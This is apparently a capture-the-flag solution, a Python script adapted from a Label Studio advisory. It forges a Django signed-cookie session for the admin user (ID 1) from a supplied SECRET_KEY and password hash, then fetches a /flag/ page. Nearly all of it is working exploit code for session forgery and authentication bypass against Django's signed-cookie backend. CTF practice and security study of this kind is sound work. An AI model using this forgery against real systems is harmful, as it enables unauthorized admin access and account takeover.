Solution:

```py
#!/usr/bin/env python3
"""Forge a Django signed cookie session as admin. Adapted from https://github.com/HumanSignal/label-studio/security/advisories/GHSA-f475-x83m-rx5m"""

import sys
import re
import django.conf
import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8000"

SECRET_KEY = input("SECRET_KEY: ").strip()
PASSWORD_HASH = input("Admin password hash: ").strip()

# Bootstrap minimal Django
django.conf.settings.configure(SECRET_KEY=SECRET_KEY)

from django.core import signing
from django.utils.crypto import salted_hmac

# Compute _auth_user_hash (Django's AbstractBaseUser.get_session_auth_hash)
auth_user_hash = salted_hmac(
    "django.contrib.auth.models.AbstractBaseUser.get_session_auth_hash",
    PASSWORD_HASH,
    secret=SECRET_KEY,
    algorithm="sha256",
).hexdigest()

session_dict = {
    "_auth_user_id": "1",
    "_auth_user_backend": "django.contrib.auth.backends.ModelBackend",
    "_auth_user_hash": auth_user_hash,
}

cookie = signing.dumps(
    session_dict,
    key=SECRET_KEY,
    salt="django.contrib.sessions.backends.signed_cookies",
    compress=True,
)

print(f"\nForged sessionid: {cookie}\n")
print("Fetching /flag/ ...")

r = requests.get(f"{TARGET}/flag/", cookies={"sessionid": cookie})
for line in r.text.split("\n"):
    if "BtSCTF{" in line:
        print(f"FLAG: {re.sub(r'<[^>]+>', '', line).strip()}")
        break
else:
    if "Access Denied" in r.text:
        print("Not authenticated as admin")
    else:
        print(f"Status: {r.status_code}")
        print(r.text[:500])
```